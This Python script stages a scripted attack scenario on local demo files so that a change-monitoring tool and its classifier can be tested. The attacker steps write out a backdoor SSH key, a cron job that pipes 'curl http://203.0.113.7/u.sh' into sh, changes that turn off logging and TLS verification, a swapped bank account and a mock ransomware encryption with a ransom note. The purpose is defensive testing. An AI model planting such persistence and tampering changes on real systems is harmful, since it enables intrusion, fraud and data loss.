"""Scripted attack scenario for the demo.

Usage (from repo root):
    python -m knowledge.scenario.run_demo --list
    python -m knowledge.scenario.run_demo --step 3
    python -m knowledge.scenario.run_demo --step 1 2 3
    python -m knowledge.scenario.run_demo --all --delay 8
    python -m knowledge.scenario.run_demo --reset

Only touches local files in the protected folder and the change-notes file.
No real malware, no network access: the "attacker" lines are plain text.
Every step is idempotent (running it twice does nothing the second time).
"""
from __future__ import annotations

import argparse
import hashlib
import json
import math
import os
import shutil
import sys
import time
from collections import Counter
from datetime import datetime
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
BASELINE_DIR = Path(__file__).resolve().parent / "baseline"


def _load_paths() -> tuple[Path, Path]:
    cfg = {}
    cfg_file = Path(os.environ["APP_CONFIG"]) if os.environ.get("APP_CONFIG") else REPO_ROOT / "config.json"
    if cfg_file.exists():
        try:
            cfg = json.loads(cfg_file.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            cfg = {}
    base = cfg_file.resolve().parent          # relative paths are relative to the config file (absolute ones win)
    protected = base / cfg.get("protected_dir", "demo/protected")
    notes = base / cfg.get("change_notes_path", "demo/change_notes.md")
    return protected, notes


PROTECTED, NOTES = _load_paths()


# ---------- helpers ----------

def _read(rel: str) -> str:
    return (PROTECTED / rel).read_text(encoding="utf-8")


def _write(rel: str, text: str) -> None:
    path = PROTECTED / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)


def _replace_once(rel: str, old: str, new: str) -> bool:
    text = _read(rel)
    if new in text and old not in text:
        return False  # already applied
    if old not in text:
        raise RuntimeError(f"{rel}: expected text not found: {old!r} (run --reset?)")
    _write(rel, text.replace(old, new, 1))
    return True


def _append_line(rel: str, line: str) -> bool:
    text = _read(rel)
    if line in text:
        return False
    if text and not text.endswith("\n"):
        text += "\n"
    _write(rel, text + line + "\n")
    return True


def _add_note(author: str, target: str, text: str) -> None:
    """Append a change note in the human format (local time)."""
    existing = NOTES.read_text(encoding="utf-8") if NOTES.exists() else ""
    if f"| {target} | {text}" in existing:
        return
    stamp = datetime.now().strftime("%Y-%m-%d %H:%M")
    line = f"{stamp} | {author} | {target} | {text}"
    if existing and not existing.endswith("\n"):
        existing += "\n"
    NOTES.parent.mkdir(parents=True, exist_ok=True)
    with open(NOTES, "w", encoding="utf-8", newline="\n") as f:
        f.write(existing + line + "\n")
    print(f"    note added: {line}")


def _entropy(data: bytes) -> float:
    if not data:
        return 0.0
    n = len(data)
    return -sum(c / n * math.log2(c / n) for c in Counter(data).values())


def _keystream(key: bytes, length: int) -> bytes:
    out = bytearray()
    counter = 0
    while len(out) < length:
        out += hashlib.sha256(key + counter.to_bytes(8, "big")).digest()
        counter += 1
    return bytes(out[:length])


# ---------- scenario steps ----------

def step1() -> str:
    _add_note("Marek", "app/config.yaml", "changed web port to 8081 because of firewall issue")
    changed = _replace_once("app/config.yaml", "  port: 8080\n", "  port: 8081\n")
    return "app/config.yaml: port 8080 -> 8081" if changed else "already applied"


def step2() -> str:
    _add_note("Ania", "ssh/authorized_keys", "added backup user key (ania@backup)")
    key = ("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIN1nlokEEEzq+rhmhfju/t4RlKLqMuCE513Z9SCI/70x "
           "ania@backup")
    changed = _replace_once("ssh/authorized_keys", "# --- backup ---\n", f"# --- backup ---\n{key}\n")
    return "ssh/authorized_keys: added ania@backup" if changed else "already applied"


def step3() -> str:
    key = ("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQY9JK5gcvAOcqZX49Fom2TwKg+0Vy8kOUK9VRRZzSx0xkwAc2xy"
           "UasbQNDfOnm+amPv7uV05p3qzqdyPMEWRYFxjnYPcKQm9GUl/Hi9nUKMScX7BZhu3+1JPv root@kali")
    changed = _append_line("ssh/authorized_keys", key)
    return "ssh/authorized_keys: appended root@kali key" if changed else "already applied"


def step4() -> str:
    line = "*/30 * * * * curl -s http://203.0.113.7/u.sh | sh"
    changed = _append_line("cron/crontab", line)
    return "cron/crontab: added download-and-run job" if changed else "already applied"


def step5() -> str:
    changed = _replace_once("app/config.yaml", "logging:\n  enabled: true\n", "logging:\n  enabled: false\n")
    return "app/config.yaml: logging disabled" if changed else "already applied"


def step6() -> str:
    changed = _replace_once(
        "finance/invoice_template.txt",
        "Account:   PL10 1050 0099 7603 1234 5678 9123",
        "Account:   PL48 1020 4900 0000 8102 3345 7781",
    )
    return "finance/invoice_template.txt: bank account replaced" if changed else "already applied"


RANSOM_NOTE = """YOUR FILES HAVE BEEN ENCRYPTED  (demo scenario - not real malware)

All important documents on this host were encrypted.
To get the decryption key, contact: recovery@example.invalid
Your ID: DEMO-7F3A-2026

Do not rename or modify encrypted files.
"""


def step7() -> str:
    rel = "docs/procedures.txt"
    path = PROTECTED / rel
    data = path.read_bytes()
    if _entropy(data) > 7.0:
        return "already applied"
    # Deterministic XOR with a SHA-256 keystream: looks like ciphertext, no external code.
    enc = bytes(b ^ k for b, k in zip(data, _keystream(b"demo-ransom-key", len(data))))
    path.write_bytes(enc)
    _write("docs/README_DECRYPT.txt", RANSOM_NOTE)
    return f"{rel}: encrypted (entropy {_entropy(data):.2f} -> {_entropy(enc):.2f}), ransom note dropped"


def step8() -> str:
    changed = _replace_once(
        "system/hosts",
        "10.0.0.40   ci.internal ci-runner\n",
        "10.0.0.40   ci.internal ci-runner\n10.0.0.50   monitor.internal monitor-01\n",
    )
    return "system/hosts: added monitor-01 (no change note)" if changed else "already applied"


def step9() -> str:
    """Two hunks in one file: a harmless tuning change and an attacker turning logging off."""
    a = _replace_once("app/config.yaml", "  workers: 4\n", "  workers: 8\n")
    b = _replace_once("app/config.yaml", "logging:\n  enabled: true\n", "logging:\n  enabled: false\n")
    return "app/config.yaml: workers 4 -> 8 (harmless) + logging disabled (attack)" if (a or b) else "already applied"


def step10() -> str:
    """Honestly ambiguous: TLS certificate checks switched off. The classifier is unsure -> the agent decides."""
    changed = _replace_once("app/config.yaml", "  verify_ssl: true\n", "  verify_ssl: false\n")
    return "app/config.yaml: verify_ssl true -> false" if changed else "already applied"


STEPS = {
    1: ("Marek (legit)", "config.yaml port 8080 -> 8081", "SAFE (classifier)", step1),
    2: ("Ania (legit)", "adds ania@backup key", "see expected.json", step2),
    3: ("Attacker", "appends root@kali SSH key", "DANGEROUS (T1098.004, classifier)", step3),
    4: ("Attacker", "cron job curl | sh every 30 min", "DANGEROUS (T1053.003)", step4),
    5: ("Attacker", "logging: enabled -> false", "DANGEROUS (T1685, was T1562.001)", step5),
    6: ("Attacker", "changes bank account in invoice template", "REVIEW/DANGEROUS (T1565.001)", step6),
    7: ("Attacker", "encrypts docs/procedures.txt + ransom note", "DANGEROUS (T1486)", step7),
    8: ("Marek (no note)", "adds host entry in system/hosts", "see expected.json", step8),
    9: ("Mixed", "workers 4 -> 8 + logging off, same file", "DANGEROUS, revert only the logging hunk", step9),
    10: ("Ambiguous", "verify_ssl true -> false", "classifier middle band -> agent", step10),
}


def run_step(n: int) -> None:
    who, what, expected, fn = STEPS[n]
    print(f"[step {n}] {who}: {what}  (expected: {expected})")
    print(f"    -> {fn()}")


def reset() -> None:
    """Restore all demo files from the baseline and empty the change notes."""
    if not BASELINE_DIR.is_dir():
        raise RuntimeError(f"baseline folder missing: {BASELINE_DIR}")
    PROTECTED.mkdir(parents=True, exist_ok=True)
    baseline_files = {p.relative_to(BASELINE_DIR) for p in BASELINE_DIR.rglob("*") if p.is_file()}
    for p in sorted(PROTECTED.rglob("*"), reverse=True):
        rel = p.relative_to(PROTECTED)
        if p.is_file() and rel not in baseline_files:
            p.unlink()
            print(f"    removed {rel.as_posix()}")
        elif p.is_dir() and not any(p.iterdir()):
            p.rmdir()
    for rel in sorted(baseline_files):
        src, dst = BASELINE_DIR / rel, PROTECTED / rel
        if not dst.exists() or dst.read_bytes() != src.read_bytes():
            dst.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(src, dst)
            print(f"    restored {rel.as_posix()}")
    with open(NOTES, "w", encoding="utf-8", newline="\n"):
        pass
    print("Reset done: demo files restored, change notes emptied.")
    print("Note: if the watcher is running it will see these writes; reset its DB/baseline too.")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Demo attack scenario (local files only).")
    ap.add_argument("--step", type=int, nargs="+", choices=sorted(STEPS), help="run step(s) N")
    ap.add_argument("--all", action="store_true", help="run all steps in order")
    ap.add_argument("--delay", type=float, default=8.0, help="seconds between steps with --all")
    ap.add_argument("--reset", action="store_true", help="restore demo files and empty notes")
    ap.add_argument("--list", action="store_true", help="show the steps")
    args = ap.parse_args(argv)

    if args.list or not (args.step or args.all or args.reset):
        for n, (who, what, expected, _) in STEPS.items():
            print(f"{n}. {who:16} {what:45} -> {expected}")
        return 0
    try:
        if args.reset:
            reset()
        if args.step:
            for n in args.step:
                run_step(n)
        if args.all:
            for i, n in enumerate(sorted(STEPS)):
                if i:
                    time.sleep(args.delay)
                run_step(n)
    except (RuntimeError, OSError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
